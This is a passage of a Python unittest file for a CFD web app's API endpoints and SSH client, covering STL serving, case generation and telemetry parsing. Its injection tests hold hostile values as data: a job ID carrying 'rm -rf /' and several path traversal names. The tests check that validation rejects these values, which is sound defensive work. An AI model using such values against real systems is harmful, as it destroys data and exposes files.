"""Automated tests for Web API endpoints and Cluster SSH client using standard unittest."""

import asyncio
import base64
import json
import os
import shutil
import tempfile
import unittest
from pathlib import Path
from unittest.mock import PropertyMock, patch

from fastapi import HTTPException

from rapidfoam.config import effective_config as merge_config_with_defaults
from rapidfoam.postproc.forces import is_symmetry_case
from rapidfoam.web import state as web_state
from rapidfoam.web.routers.case import (
    api_case_cancel,
    api_case_check_exists,
    api_case_download,
    api_case_download_active,
    api_case_download_progress,
    api_case_generate_and_submit,
    api_geometry_domain_box,
)
from rapidfoam.web.routers.cases import api_case_delete, api_list_cases
from rapidfoam.web.routers.cluster import api_get_saved_config
from rapidfoam.web.routers.config import (
    api_config_defaults,
    api_config_load_file,
    api_config_templates,
)
from rapidfoam.web.routers.stl import (
    api_get_case_stl_file,
    api_get_stl_file,
    api_stl_check_exists,
    api_stl_list,
)
from rapidfoam.web.routers.telemetry import (
    api_telemetry_export,
    api_telemetry_forces,
    api_telemetry_grid,
    api_telemetry_logs,
    api_telemetry_mesh,
    api_telemetry_residuals,
    api_telemetry_solver,
    api_telemetry_surface,
)
from rapidfoam.web.schemas import (
    CaseDownloadRequest,
    DomainBoxRequest,
    GenerateCaseRequest,
    JobCancelRequest,
)
from rapidfoam.web.services import telemetry as _telemetry_service
from rapidfoam.web.services.telemetry import parse_residuals_from_log, parse_solver_diagnostics_from_log
from rapidfoam.web.ssh_client import FILE_BEGIN, FILE_END, ClusterSSHClient, _parse_marked_bundle
from rapidfoam.web.state import _download_progress, ssh_client


class TestWebAPI(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.sample_stl = Path("stl/sample_wing.stl")
        if not cls.sample_stl.exists():
            cls.sample_stl.parent.mkdir(parents=True, exist_ok=True)
            cls.sample_stl.write_text(
                "solid sample_wing\n"
                "  facet normal 0 0 1\n"
                "    outer loop\n"
                "      vertex 0 0 0\n"
                "      vertex 1 0 0\n"
                "      vertex 0 1 0\n"
                "    endloop\n"
                "  endfacet\n"
                "endsolid sample_wing\n"
            )
            cls.created_stl = True
        else:
            cls.created_stl = False

    @classmethod
    def tearDownClass(cls):
        if getattr(cls, "created_stl", False) and cls.sample_stl.exists():
            cls.sample_stl.unlink(missing_ok=True)

    def setUp(self):
        # Remote telemetry is cached briefly; never leak state across tests.
        _telemetry_service.clear_remote_telemetry_cache()
        from rapidfoam.web.routers import cases as _cases_router
        _cases_router._invalidate_local_cases_cache()
        # The domain preview measures frontal areas into generation's cache under cases/: keep the
        # project's own cache untouched, and let background measurements finish before the folder goes.
        from rapidfoam.web.routers import case as _case_router
        from rapidfoam.web.services.geometry import wait_for_background_measurements

        area_tmp = tempfile.TemporaryDirectory()
        self.addCleanup(area_tmp.cleanup)
        self.addCleanup(wait_for_background_measurements)
        p = patch.object(_case_router, "frontal_area_cache_file", lambda _root: Path(area_tmp.name) / "area.json")
        p.start()
        self.addCleanup(p.stop)

    def test_saved_cluster_config(self):
        """Test retrieving cached cluster config with password redacted."""
        with tempfile.TemporaryDirectory() as tmp, \
                patch.object(web_state, "CREDENTIALS_FILE", Path(tmp) / "cluster.json"):
            res = asyncio.run(api_get_saved_config())
        self.assertIn("host", res)
        self.assertIn("username", res)
        self.assertIn("remote_repo_path", res)
        self.assertIn("has_saved_password", res)
        self.assertNotIn("saved_password", res)

    def test_config_schema_defaults(self):
        """Test schema defaults endpoint."""
        res = asyncio.run(api_config_defaults())
        self.assertIn("default_config", res)
        self.assertIn("fidelity_presets", res)
        self.assertIn("fast", res["fidelity_presets"])
        self.assertIn("standard", res["fidelity_presets"])
        standard = res["fidelity_presets"]["standard"]
        self.assertEqual(standard.get("layers", {}).get("y_plus_target"), 30)
        self.assertFalse(standard.get("layers", {}).get("ground_layers"))
        self.assertEqual(standard.get("mesh", {}).get("cells_per_length"), 30)
        self.assertIn("mesh", standard)
        self.assertIn("solver", standard)
        # The full preset generation uses is exposed (PAIN_POINTS #9b/#1).
        self.assertEqual(standard["layers"]["nLayerIter"], 75)
        self.assertEqual(standard["layers"]["nRelaxIter"], 15)
        self.assertEqual(standard["snap"]["nSolveIter"], 300)
        self.assertEqual(standard["snap"]["nFeatureSnapIter"], 20)
        self.assertEqual(res["default_config"]["snap"]["nRelaxIter"], 20)
        self.assertEqual(standard["slurm"]["time"], "08:00:00")
        self.assertEqual(standard["slurm"]["mem_per_cpu"], "2G")
        self.assertEqual(standard["mesh"]["resolveFeatureAngle"], 35)

    def test_config_templates(self):
        """Test templates list endpoint."""
        templates = asyncio.run(api_config_templates())
        self.assertIsInstance(templates, list)
        self.assertTrue(any(t["filename"] == "config.json" for t in templates))

    def test_config_load_file(self):
        """Test loading config.json."""
        res = asyncio.run(api_config_load_file("config.json"))
        self.assertEqual(res["filename"], "config.json")
        self.assertIn("raw_config", res)
        self.assertEqual(res["raw_config"]["case_name"], "my_case")

    def test_config_load_file_traversal_blocked(self):
        """Test that directory traversal in load-file is blocked."""
        with self.assertRaises(HTTPException) as ctx:
            asyncio.run(api_config_load_file("../secret.json"))
        self.assertEqual(ctx.exception.status_code, 404)

    def test_stl_list(self):
        """Test listing STLs in stl/ directory without duplicate paths."""
        stls = asyncio.run(api_stl_list())
        self.assertIsInstance(stls, list)
        filenames = [s["filename"] for s in stls]
        self.assertEqual(len(filenames), len(set(filenames)))

    def test_stl_file_serving(self):
        """Test serving raw STL file."""
        res = asyncio.run(api_get_stl_file("sample_wing.stl"))
        self.assertEqual(res.status_code, 200)
        self.assertTrue(Path(res.path).exists())

    def test_case_stl_prefers_the_case_copy(self):
        # Regression: the Telemetry 2D/3D views only read stl/, so a local case whose STLs live in
        # constant/triSurface/ was shown as "Geometry is not available locally (cluster-only case)".
        case = Path("cases/_test_case_stl_lookup")
        self.addCleanup(lambda: shutil.rmtree(case, ignore_errors=True))
        tri = case / "constant" / "triSurface"
        tri.mkdir(parents=True)
        (tri / "sample_wing.stl").write_text("solid case_copy\nendsolid case_copy\n")
        (tri / "only_here.stl").write_text("solid only_here\nendsolid only_here\n")

        res = asyncio.run(api_get_case_stl_file("_test_case_stl_lookup", "sample_wing.stl"))
        self.assertEqual(Path(res.path).resolve(), (tri / "sample_wing.stl").resolve())
        res = asyncio.run(api_get_case_stl_file("_test_case_stl_lookup", "only_here.stl"))
        self.assertEqual(Path(res.path).name, "only_here.stl")
        # Not in the case: falls back to the project stl/ folder.
        (tri / "sample_wing.stl").unlink()
        res = asyncio.run(api_get_case_stl_file("_test_case_stl_lookup", "sample_wing.stl"))
        self.assertEqual(Path(res.path).resolve(), self.sample_stl.resolve())

    def test_case_stl_sends_a_display_copy_of_large_files(self):
        # Regression: the DrivAer body (650 MB ASCII) was sent whole and the browser could not parse it.
        from rapidfoam.geometry.stl import write_stl
        from rapidfoam.web.routers import stl as stl_router

        case = Path("cases/_test_case_stl_preview")
        self.addCleanup(lambda: shutil.rmtree(case, ignore_errors=True))
        tri = case / "constant" / "triSurface"
        tri.mkdir(parents=True)
        h = 1.0 / 60
        facets = []
        for i in range(60):
            for j in range(60):
                a, b = (i * h, 0.0, j * h), ((i + 1) * h, 0.0, j * h)
                c, d = ((i + 1) * h, 0.0, (j + 1) * h), (i * h, 0.0, (j + 1) * h)
                facets += [((0.0, 1.0, 0.0), a, b, c), ((0.0, 1.0, 0.0), a, c, d)]
        write_stl(tri / "big.stl", "big", facets)

        small = asyncio.run(api_get_case_stl_file("_test_case_stl_preview", "big.stl"))
        self.assertEqual(Path(small.path).resolve(), (tri / "big.stl").resolve())  # under the limit: as is

        with patch.object(stl_router, "PREVIEW_MIN_BYTES", 0), \
                patch.object(stl_router, "_PREVIEW_DIR", Path(tempfile.mkdtemp())):
            res = asyncio.run(api_get_case_stl_file("_test_case_stl_preview", "big.stl"))
            preview = Path(res.path)
            self.assertNotEqual(preview.resolve(), (tri / "big.stl").resolve())
            self.assertIn("of 7200 triangles", res.headers["x-rapidfoam-preview"])
            n = int.from_bytes(preview.read_bytes()[80:84], "little")
            self.assertEqual(preview.stat().st_size, 84 + 50 * n)
            self.assertLessEqual(n, 7200)  # coarser than the grid; reduction is tested in test_geometry_preview
            again = asyncio.run(api_get_case_stl_file("_test_case_stl_preview", "big.stl"))
            self.assertEqual(Path(again.path), preview)  # cached, not rebuilt
            # The copy's own box is up to a cell smaller: the original's exact bounds travel with it.
            for r in (res, again):
                bounds = [float(v) for v in r.headers["x-rapidfoam-bounds"].split(",")]
                self.assertEqual(len(bounds), 6)
                for got, want in zip(bounds, [0.0, 0.0, 0.0, 1.0, 0.0, 1.0]):
                    self.assertAlmostEqual(got, want, places=6)

    def _library(self):
        """A temporary project root with an stl/ folder, for the library endpoints."""
        from rapidfoam.web.routers import stl as stl_router

        root = Path(tempfile.mkdtemp())
        self.addCleanup(lambda: shutil.rmtree(root, ignore_errors=True))
        (root / "stl").mkdir()
        for target, value in (("PROJECT_ROOT", root), ("_PREVIEW_DIR", root / "previews")):
            p = patch.object(stl_router, target, value)
            p.start()
            self.addCleanup(p.stop)
        return stl_router, root / "stl"

    @staticmethod
    def _plate_stl(path, n=40):
        from rapidfoam.geometry.stl import write_stl

        h = 2.0 / n
        facets = []
        for i in range(n):
            for j in range(n):
                a, b = (i * h, 0.5, j * h), ((i + 1) * h, 0.5, j * h)
                c, d = ((i + 1) * h, 0.5, (j + 1) * h), (i * h, 0.5, (j + 1) * h)
                facets += [((0.0, 1.0, 0.0), a, b, c), ((0.0, 1.0, 0.0), a, c, d)]
        write_stl(path, path.stem, facets)

    def test_library_stl_sends_a_display_copy_with_exact_bounds(self):
        # Regression: uploading the DrivAer body in Case setup sent 650 MB back to the browser and froze it.
        stl_router, lib = self._library()
        self._plate_stl(lib / "car.stl")
        with patch.object(stl_router, "PREVIEW_MIN_BYTES", 0):
            res = asyncio.run(api_get_stl_file("car.stl"))
        self.assertNotEqual(Path(res.path).resolve(), (lib / "car.stl").resolve())
        self.assertIn("of 3200 triangles", res.headers["x-rapidfoam-preview"])
        bounds = [float(v) for v in res.headers["x-rapidfoam-bounds"].split(",")]
        for got, want in zip(bounds, [0.0, 0.5, 0.0, 2.0, 0.5, 2.0]):
            self.assertAlmostEqual(got, want, places=6)
        small = asyncio.run(api_get_stl_file("car.stl"))  # under the limit: the file itself
        self.assertEqual(Path(small.path).resolve(), (lib / "car.stl").resolve())

    def test_stl_list_parses_each_file_version_once(self):
        # Regression: every listing re-parsed every STL inside the event loop (about a minute for the
        # DrivAer files), which stalled the whole Studio.
        import os

        from rapidfoam.geometry.stl import stl_info as real_stl_info

        stl_router, lib = self._library()
        self._plate_stl(lib / "car.stl")
        with patch.object(stl_router, "stl_info", side_effect=real_stl_info) as spy:
            first = asyncio.run(api_stl_list())
            second = asyncio.run(api_stl_list())
            self.assertEqual(spy.call_count, 1)
            self.assertEqual(first, second)
            self.assertEqual(first[0]["triangles"], 3200)
            st = (lib / "car.stl").stat()
            os.utime(lib / "car.stl", ns=(st.st_atime_ns, st.st_mtime_ns + 10**9))  # a new version
            asyncio.run(api_stl_list())
            self.assertEqual(spy.call_count, 2)

        # Requests arriving together (the page lists the library from several places) share one parse.
        import threading
        import time

        def slow_info(path):
            time.sleep(0.3)
            return real_stl_info(path)

        os.utime(lib / "car.stl", ns=(st.st_atime_ns, st.st_mtime_ns + 2 * 10**9))
        with patch.object(stl_router, "stl_info", side_effect=slow_info) as spy:
            threads = [threading.Thread(target=stl_router._stl_info_cached, args=(lib / "car.stl",))
                       for _ in range(3)]
            for t in threads:
                t.start()
            for t in threads:
                t.join()
            self.assertEqual(spy.call_count, 1)

        # A server restart (empty memory cache) reads the saved result instead of parsing again.
        stl_router._info_cache.clear()
        with patch.object(stl_router, "stl_info", side_effect=real_stl_info) as spy:
            after_restart = asyncio.run(api_stl_list())
            self.assertEqual(spy.call_count, 0)
            self.assertEqual(after_restart, first)

    def test_stl_upload_streams_to_disk_and_reports_bounds(self):
        import io

        from fastapi import UploadFile

        from rapidfoam.web.routers.stl import api_stl_upload

        stl_router, lib = self._library()
        src = Path(tempfile.mkdtemp()) / "body.stl"
        self.addCleanup(lambda: shutil.rmtree(src.parent, ignore_errors=True))
        self._plate_stl(src)
        data = src.read_bytes()
        res = asyncio.run(api_stl_upload(UploadFile(file=io.BytesIO(data), filename="body.stl")))
        self.assertTrue(res["success"])
        self.assertEqual(res["filename"], "body.stl")
        self.assertEqual(res["size_bytes"], len(data))
        self.assertEqual(res["triangles"], 3200)
        self.assertEqual((lib / "body.stl").read_bytes(), data)
        self.assertEqual(list(lib.glob("*.part")), [])

    def test_case_stl_rejects_bad_names(self):
        for case_name, filename, code in (
            ("bad;name", "wing.stl", 400),
            ("../etc", "wing.stl", 400),
            ("_test_case_stl_lookup", "case_config.json", 400),
            ("_no_such_case_", "../../pyproject.stl", 404),
        ):
            with self.subTest(case=case_name, file=filename):
                with self.assertRaises(HTTPException) as ctx:
                    asyncio.run(api_get_case_stl_file(case_name, filename))
                self.assertEqual(ctx.exception.status_code, code)

    def test_validation_endpoint(self):
        """Test generating/validating a config."""
        test_cfg_path = Path("configs/test_case_web.json")
        self.addCleanup(lambda: test_cfg_path.unlink(missing_ok=True))

        valid_cfg = {
            "case_name": "test_case_web",
            "stl_files": ["sample_wing.stl"],
            "flow": {"velocity": 20.0, "direction": "-z", "ground_mode": "moving"},
            "outputs": {"drag_axis": "-z", "downforce_axis": "-y"},
            "parallel": {"n_procs": 16},
        }

        req = GenerateCaseRequest(
            config=valid_cfg,
            upload_to_cluster=False,
            generate_remotely=False,
            submit_slurm=False,
            generate_locally=False,
        )
        res = asyncio.run(api_case_generate_and_submit(req))
        self.assertTrue(res["success"])
        self.assertEqual(res["case_name"], "test_case_web")

    def test_case_name_validation_injection(self):
        """Test that malicious case names are rejected."""
        invalid_cfgs = [
            {"case_name": "bad;name", "stl_files": ["sample_wing.stl"]},
            {"case_name": "bad'name", "stl_files": ["sample_wing.stl"]},
            {"case_name": "bad name", "stl_files": ["sample_wing.stl"]},
        ]
        for cfg in invalid_cfgs:
            req = GenerateCaseRequest(
                config=cfg,
                upload_to_cluster=False,
                generate_remotely=False,
                submit_slurm=False,
                generate_locally=False,
            )
            with self.assertRaises(HTTPException) as ctx:
                asyncio.run(api_case_generate_and_submit(req))
            self.assertEqual(ctx.exception.status_code, 400)

    def test_job_id_validation_injection(self):
        """Test that non-numeric job IDs are rejected in job cancel."""
        req = JobCancelRequest(job_id="123; rm -rf /")
        with self.assertRaises(HTTPException) as ctx:
            asyncio.run(api_case_cancel(req))
        self.assertEqual(ctx.exception.status_code, 400)

    def test_missing_local_stl_is_rejected_before_generating(self):
        """A config referencing an absent STL must fail loudly, not silently skip."""
        case_name = "test_case_missing_stl"
        cfg_path = Path(f"configs/{case_name}.json")
        case_dir = Path(f"cases/{case_name}")
        self.addCleanup(lambda: cfg_path.unlink(missing_ok=True))
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))

        cfg = {
            "case_name": case_name,
            "stl_files": ["definitely_absent_geometry.stl"],
            "flow": {"velocity": 20.0, "direction": "-z", "ground_mode": "moving"},
            "outputs": {"drag_axis": "-z", "downforce_axis": "-y"},
        }
        req = GenerateCaseRequest(
            config=cfg,
            upload_to_cluster=False,
            generate_remotely=False,
            submit_slurm=False,
            generate_locally=True,
        )
        with self.assertRaises(HTTPException) as ctx:
            asyncio.run(api_case_generate_and_submit(req))
        self.assertEqual(ctx.exception.status_code, 400)
        self.assertIn("STL", ctx.exception.detail)
        self.assertIn("definitely_absent_geometry.stl", ctx.exception.detail)
        self.assertFalse(case_dir.exists())
        self.assertFalse(cfg_path.exists())

    def test_local_case_generation(self):
        """Test local case generation through the API endpoint."""
        case_name = "test_case_local_gen"
        test_cfg_path = Path(f"configs/{case_name}.json")
        test_case_dir = Path(f"cases/{case_name}")
        self.addCleanup(lambda: test_cfg_path.unlink(missing_ok=True))
        self.addCleanup(lambda: shutil.rmtree(test_case_dir, ignore_errors=True))

        valid_cfg = {
            "case_name": case_name,
            "stl_files": ["sample_wing.stl"],
            "flow": {"velocity": 20.0, "direction": "-z", "ground_mode": "moving"},
            "outputs": {"drag_axis": "-z", "downforce_axis": "-y"},
            "parallel": {"n_procs": 8},
        }

        req = GenerateCaseRequest(
            config=valid_cfg,
            upload_to_cluster=False,
            generate_remotely=False,
            submit_slurm=False,
            generate_locally=True,
        )
        res = asyncio.run(api_case_generate_and_submit(req))
        self.assertTrue(res["success"])
        self.assertTrue(res["local_actions"].get("generated_locally"))
        self.assertTrue((test_case_dir / "system" / "controlDict").is_file())

    def test_telemetry_logs_whitelist(self):
        """Test that arbitrary log_types are rejected."""
        with self.assertRaises(HTTPException) as ctx:
            asyncio.run(api_telemetry_logs("my_case", log_type="malicious_type"))
        self.assertEqual(ctx.exception.status_code, 400)

    def test_telemetry_forces_and_convergence(self):
        """Test telemetry forces calculation and symmetry scaling."""
        case_name = "test_case_telemetry"
        case_dir = Path(f"cases/{case_name}")
        forces_dir = case_dir / "postProcessing" / "forces" / "0"
        forces_dir.mkdir(parents=True, exist_ok=True)
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))

        # Write force.dat with total(fx fy fz)
        force_lines = ["# Time total(fx fy fz) pressure(fx fy fz) viscous(fx fy fz)\n"]
        for i in range(1, 60):
            # t, total(0.0 -200.0 -50.0) -> fy=-200, fz=-50
            force_lines.append(f"{i} (0.0 -200.0 -50.0) (0 0 0) (0 0 0)\n")
        (forces_dir / "force.dat").write_text("".join(force_lines))

        res = asyncio.run(api_telemetry_forces(case_name))
        self.assertTrue(res["has_data"])
        self.assertEqual(res["case_name"], case_name)
        self.assertEqual(res["total_iterations"], 59)
        # Default axes: drag = -fz = 50.0, df = -fy = 200.0
        self.assertAlmostEqual(res["drag_avg"], 50.0, places=1)
        self.assertAlmostEqual(res["downforce_avg"], 200.0, places=1)

    def test_telemetry_per_part_forces(self):
        """Per-component forces_<part> outputs are summarised separately."""
        case_name = "test_case_per_part"
        case_dir = Path(f"cases/{case_name}")
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))

        combined = case_dir / "postProcessing" / "forces" / "0"
        combined.mkdir(parents=True, exist_ok=True)
        lines = ["# Time total(fx fy fz) pressure(fx fy fz) viscous(fx fy fz)\n"]
        for i in range(1, 60):
            lines.append(f"{i} (0.0 -100.0 -20.0) (0 0 0) (0 0 0)\n")
        (combined / "force.dat").write_text("".join(lines))

        for part, fy, fz in (("front_wing", -60.0, -5.0), ("rear_wing", -40.0, -15.0)):
            d = case_dir / "postProcessing" / f"forces_{part}" / "0"
            d.mkdir(parents=True, exist_ok=True)
            part_lines = ["# Time total(fx fy fz) pressure(fx fy fz) viscous(fx fy fz)\n"]
            for i in range(1, 60):
                part_lines.append(f"{i} (0.0 {fy} {fz}) (0 0 0) (0 0 0)\n")
            (d / "force.dat").write_text("".join(part_lines))

        res = asyncio.run(api_telemetry_forces(case_name))
        self.assertTrue(res["has_data"])
        self.assertIn("front_wing", res["per_part"])
        self.assertIn("rear_wing", res["per_part"])
        # drag = -fz, downforce = -fy
        self.assertAlmostEqual(res["per_part"]["front_wing"]["drag"], 5.0, places=1)
        self.assertAlmostEqual(res["per_part"]["front_wing"]["downforce"], 60.0, places=1)
        self.assertAlmostEqual(res["per_part"]["rear_wing"]["drag"], 15.0, places=1)
        self.assertAlmostEqual(res["per_part"]["rear_wing"]["downforce"], 40.0, places=1)

    def test_local_case_does_not_hit_remote_when_connected(self):
        """A case that exists locally is served locally even while connected, so
        the live-telemetry poll never blocks on SSH for a local view."""
        from rapidfoam.web.services import telemetry as svc

        case_name = "test_case_local_present"
        case_dir = Path(f"cases/{case_name}")
        forces_dir = case_dir / "postProcessing" / "forces" / "0"
        forces_dir.mkdir(parents=True, exist_ok=True)
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))
        lines = ["# Time total(fx fy fz) pressure(fx fy fz) viscous(fx fy fz)\n"]
        for i in range(1, 40):
            lines.append(f"{i} (0.0 -100.0 -20.0) (0 0 0) (0 0 0)\n")
        (forces_dir / "force.dat").write_text("".join(lines))

        calls = {"n": 0}

        def fake_bundle(specs, report=None, timeout=10.0):
            calls["n"] += 1
            return {}

        with patch.object(ClusterSSHClient, "is_connected", new_callable=PropertyMock, return_value=True), \
                patch.object(ssh_client, "read_remote_bundle", side_effect=fake_bundle):
            svc.clear_remote_telemetry_cache()
            res = asyncio.run(api_telemetry_forces(case_name))

        self.assertTrue(res["has_data"])
        self.assertEqual(calls["n"], 0, "local case must not read the remote bundle")

    def test_telemetry_mesh_quality(self):
        """Mesh endpoint parses checkMesh metrics and boundary-layer coverage."""
        case_name = "test_case_mesh_quality"
        case_dir = Path(f"cases/{case_name}")
        case_dir.mkdir(parents=True, exist_ok=True)
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))

        (case_dir / "log.checkMesh").write_text(
            "    cells:            2000\n"
            "    Max aspect ratio = 12.5 OK.\n"
            "    Mesh non-orthogonality Max: 45.2 average: 3.1\n"
            "    Max skewness = 1.2 OK.\n"
            "Mesh OK.\n\nEnd\n",
            encoding="utf-8",
        )
        (case_dir / "log.snappyHexMesh").write_text(
            "patch    faces        layers        overall thickness\n"
            "                  target   mesh     [m]       [%]\n"
            "-----    -----    -----    ----     ---       ---\n"
            "geometry 124862   2        2        0.000895  99.6\n",
            encoding="utf-8",
        )
        (case_dir / "case_config.json").write_text(
            json.dumps({"layers": {"n_layers": 2, "y_plus_target": 40}}), encoding="utf-8"
        )
        yplus_dir = case_dir / "postProcessing" / "yPlus" / "0"
        yplus_dir.mkdir(parents=True, exist_ok=True)
        (yplus_dir / "yPlus.dat").write_text(
            "# Time\tpatch\tmin\tmax\taverage\n"
            "0\tgeometry\t10.0\t80.0\t45.0\n",
            encoding="utf-8",
        )

        res = asyncio.run(api_telemetry_mesh(case_name))
        self.assertTrue(res["has_data"])
        self.assertTrue(res["ok"])
        self.assertEqual(res["stats"]["cells"], 2000)
        self.assertEqual(res["layers"]["geometry"]["layers"], 2)
        self.assertAlmostEqual(res["layers"]["geometry"]["coverage"], 1.0)
        self.assertAlmostEqual(res["layers"]["geometry"]["thickness_fraction"], 0.996)
        self.assertEqual(res["target_layers"], 2)
        # Extended report surfaces metrics, cell types and patches.
        self.assertTrue(any(m["key"] == "max_non_ortho" for m in res["metrics"]))
        self.assertIn("patches", res)
        self.assertIn("cell_types", res)
        # Realised y+ is cross-referenced against the sizing target.
        self.assertTrue(res["y_plus"]["available"])
        self.assertEqual(res["y_plus"]["target"], 40.0)
        self.assertAlmostEqual(res["y_plus"]["patches"]["geometry"]["average"], 45.0)
        self.assertEqual(res["y_plus"]["missed"], [])

    def test_telemetry_mesh_first_layer_coverage(self):
        """The mesh endpoint reports first-layer coverage from the preserved field."""
        case_name = "test_case_mesh_first_layer"
        case_dir = Path(f"cases/{case_name}")
        case_dir.mkdir(parents=True, exist_ok=True)
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))
        (case_dir / "log.checkMesh").write_text("    cells: 100\nMesh OK.\n\nEnd\n", encoding="utf-8")
        (case_dir / "case_config.json").write_text(
            json.dumps({"layers": {"n_layers": 8}}), encoding="utf-8"
        )
        field_dir = case_dir / "meshDiagnostics" / "processor0_constant"
        field_dir.mkdir(parents=True, exist_ok=True)
        (field_dir / "nSurfaceLayers").write_bytes(
            b"FoamFile\n{\n    version 2.0;\n    format ascii;\n    class volScalarField;\n}\n\n"
            b"dimensions [0 0 0 0 0 0 0];\n\ninternalField uniform 0;\n\nboundaryField\n{\n"
            b"    geometry\n    {\n        type calculated;\n"
            b"        value nonuniform List<scalar> \n4\n(\n0\n2\n8\n8\n)\n;\n    }\n}\n"
        )

        res = asyncio.run(api_telemetry_mesh(case_name))
        self.assertTrue(res["has_data"])
        first = res["first_layer"]
        self.assertTrue(first["available"])
        self.assertEqual(first["body"]["faces"], 4)
        self.assertEqual(first["body"]["layered"], 3)
        self.assertAlmostEqual(first["body"]["coverage"], 0.75)

    def test_telemetry_mesh_reads_the_first_layer_summary(self):
        """With the job's first_layer.json present, the mesh endpoint uses it and decodes no field."""
        case_name = "test_case_mesh_layer_summary"
        case_dir = Path(f"cases/{case_name}")
        (case_dir / "meshDiagnostics").mkdir(parents=True, exist_ok=True)
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))
        (case_dir / "log.checkMesh").write_text("    cells: 100\nMesh OK.\n\nEnd\n", encoding="utf-8")
        (case_dir / "case_config.json").write_text(json.dumps({"layers": {"n_layers": 8}}), encoding="utf-8")
        coverage = {
            "available": True,
            "patches": {"body": {"faces": 4, "layered": 3, "coverage": 0.75, "mean": 4.5,
                                 "histogram": {"0": 1, "2": 1, "8": 2}}},
            "body": {"faces": 4, "layered": 3, "coverage": 0.75, "histogram": {"0": 1, "2": 1, "8": 2}},
            "note": "first-layer coverage 75% of 4 wetted faces (25% carry no prism layer)",
        }
        (case_dir / "meshDiagnostics" / "first_layer.json").write_text(
            json.dumps({"schema": 1, "source_files": 1, "coverage": coverage}), encoding="utf-8"
        )

        with patch("rapidfoam.web.routers.telemetry.cached_first_layer_coverage") as decode:
            res = asyncio.run(api_telemetry_mesh(case_name))
        decode.assert_not_called()
        first = res["first_layer"]
        self.assertEqual(first["source"], "summary")
        self.assertEqual(first["body"]["layered"], 3)
        self.assertEqual(first["body"]["histogram"], {0: 1, 2: 1, 8: 2})

    def test_telemetry_mesh_flags_refinement_cap(self):
        """The mesh endpoint reports a mesh cut short at maxGlobalCells, like evaluate_case."""
        case_name = "test_case_mesh_refinement_cap"
        case_dir = Path(f"cases/{case_name}")
        case_dir.mkdir(parents=True, exist_ok=True)
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))
        (case_dir / "log.checkMesh").write_text("    cells: 100\nMesh OK.\n\nEnd\n", encoding="utf-8")
        (case_dir / "log.snappyHexMesh").write_text(
            "No cells marked for refinement since reached limit 32000000.\n", encoding="utf-8"
        )
        (case_dir / "case_config.json").write_text(json.dumps({"layers": {"n_layers": 2}}), encoding="utf-8")

        res = asyncio.run(api_telemetry_mesh(case_name))
        self.assertTrue(res["refinement_cap"]["reached"])
        self.assertEqual(res["refinement_cap"]["limit"], 32000000)
        self.assertFalse(res["ok"])
        self.assertTrue(any(i.startswith("mesh truncated") for i in res["issues"]))

    _LAYER_FIELD = (
        b"FoamFile\n{\n    version 2.0;\n    format ascii;\n    class volScalarField;\n}\n\n"
        b"dimensions [0 0 0 0 0 0 0];\n\ninternalField uniform 0;\n\nboundaryField\n{\n"
        b"    geometry\n    {\n        type calculated;\n"
        b"        value nonuniform List<scalar> \n4\n(\n%s\n)\n;\n    }\n}\n"
    )

    def test_local_layer_coverage_is_cached_until_the_file_changes(self):
        """Regression: the 5 s mesh poll re-decoded 150-330 MB of layer fields every time."""
        import os
        from unittest import mock

        from rapidfoam.postproc import layerfields
        from rapidfoam.web.services import telemetry as svc

        with tempfile.TemporaryDirectory() as tmp:
            field = Path(tmp) / "nSurfaceLayers"
            field.write_bytes(self._LAYER_FIELD % b"0\n2\n8\n8")
            svc.clear_remote_telemetry_cache()
            self.addCleanup(svc.clear_remote_telemetry_cache)
            real = layerfields.first_layer_coverage
            with mock.patch.object(layerfields, "first_layer_coverage", side_effect=real) as spy:
                first = svc.cached_first_layer_coverage([field])
                second = svc.cached_first_layer_coverage([field])
                self.assertEqual(spy.call_count, 1, "unchanged files must not be decoded again")
                self.assertEqual(first, second)
                self.assertAlmostEqual(first["body"]["coverage"], 0.75)
                # A caller mutating the result must not corrupt the cache.
                second["body"]["coverage"] = -1
                self.assertAlmostEqual(svc.cached_first_layer_coverage([field])["body"]["coverage"], 0.75)
                # Re-meshing rewrites the file: the cache must notice.
                field.write_bytes(self._LAYER_FIELD % b"0\n0\n8\n8")
                stamp = field.stat().st_mtime_ns + 10_000_000
                os.utime(field, ns=(stamp, stamp))
                third = svc.cached_first_layer_coverage([field])
                self.assertEqual(spy.call_count, 2)
                self.assertAlmostEqual(third["body"]["coverage"], 0.5)

    def test_telemetry_mesh_reads_layering_log(self):
        """Two-pass layering coverage must come from log.snappyHexMesh.layering."""
        case_name = "test_case_mesh_layering"
        case_dir = Path(f"cases/{case_name}")
        case_dir.mkdir(parents=True, exist_ok=True)
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))
        (case_dir / "log.checkMesh").write_text("    cells: 100\nMesh OK.\n\nEnd\n", encoding="utf-8")
        # Pass-1 snappy log carries no layers (addLayers false).
        (case_dir / "log.snappyHexMesh").write_text(
            "patch    faces    layers    overall thickness\n"
            "                  target   mesh     [m]       [%]\n"
            "-----    -----    -----    ----     ---       ---\n"
            "geometry 100      5        0        0         0\n",
            encoding="utf-8",
        )
        (case_dir / "log.snappyHexMesh.layering").write_text(
            "patch    faces    layers    overall thickness\n"
            "                  target   mesh     [m]       [%]\n"
            "-----    -----    -----    ----     ---       ---\n"
            "geometry 100      5        5.0      0.0108    92.6\n",
            encoding="utf-8",
        )
        (case_dir / "case_config.json").write_text(
            json.dumps({"layers": {"n_layers": 5}}), encoding="utf-8"
        )

        res = asyncio.run(api_telemetry_mesh(case_name))
        self.assertTrue(res["has_data"])
        self.assertIn("geometry", res["layers"])
        self.assertAlmostEqual(res["layers"]["geometry"]["layers"], 5.0)

    def test_telemetry_mesh_reports_field_diagnostics(self):
        """fieldMinMax (y+ max location) is surfaced."""
        case_name = "test_case_field_data"
        case_dir = Path(f"cases/{case_name}")
        case_dir.mkdir(parents=True, exist_ok=True)
        self.addCleanup(lambda: shutil.rmtree(case_dir, ignore_errors=True))
        (case_dir / "log.checkMesh").write_text("    cells: 100\nMesh OK.\n\nEnd\n", encoding="utf-8")
